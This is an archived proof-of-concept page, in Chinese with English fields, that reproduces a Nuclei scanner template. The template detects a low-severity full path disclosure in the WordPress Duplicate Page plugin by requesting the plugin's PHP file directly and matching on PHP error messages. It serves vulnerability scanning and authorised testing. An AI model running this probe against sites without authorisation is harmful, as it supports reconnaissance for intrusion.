---
title: 'wp-duplicate-page-fpd: WordPress Duplicate Page - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Duplicate Page
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duplicate-page-fpd.yaml
biupoc_url: https://poc.biu.life/ti/HYkmEPbr5xlEnjKxWWBhggbU1OlmDcSBMSOlhdLbOmbcB6p_IS5aBaJWhmtazK6WP_H5lb1hH2kuBz1cm0tiXSriE3xFqLaHSbQMSUKkgm4tfP_75Q
references:
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20901399687
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-duplicate-page-full-path-disclosure_28624
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20901399601
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://pentest-tools.com/vulnerabilities-exploits/duplicate-post-full-path-disclosure_28523
- https://patchstack.com/database/wordpress/plugin/duplicator/vulnerability/wordpress-duplicator-plugin-1-5-9-full-path-disclosure-vulnerability
---

# wp-duplicate-page-fpd: WordPress Duplicate Page - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HYkmEPbr5xlEnjKxWWBhggbU1OlmDcSBMSOlhdLbOmbcB6p_IS5aBaJWhmtazK6WP_H5lb1hH2kuBz1cm0tiXSriE3xFqLaHSbQMSUKkgm4tfP_75Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Duplicate Page
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin Duplicate Page files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-duplicate-page-fpd

info:
  name: WordPress Duplicate Page - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Duplicate Page files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/duplicate-page/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/duplicate-page"
  tags: wp,wordpress,wp-plugin,fpd,duplicate-page,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/duplicate-page/duplicatepage.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "duplicate-page")'
        condition: and
# digest: 4a0a00473045022100aa67282a6cc74209fcc75ead5acc0eed7f66c189d62cb86c784f3fb92b7939a4022014953c93d6e268adeab0f36595feeb29771584161926086ef587f64ceba339af:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-duplicate-page-fpd-wordpress-duplicate-page-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-duplicate-page-fpd-wordpress-duplicate-page-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duplicate-page-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20901399687
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-duplicate-page-full-path-disclosure_28624
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20901399601
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://pentest-tools.com/vulnerabilities-exploits/duplicate-post-full-path-disclosure_28523
- https://patchstack.com/database/wordpress/plugin/duplicator/vulnerability/wordpress-duplicator-plugin-1-5-9-full-path-disclosure-vulnerability
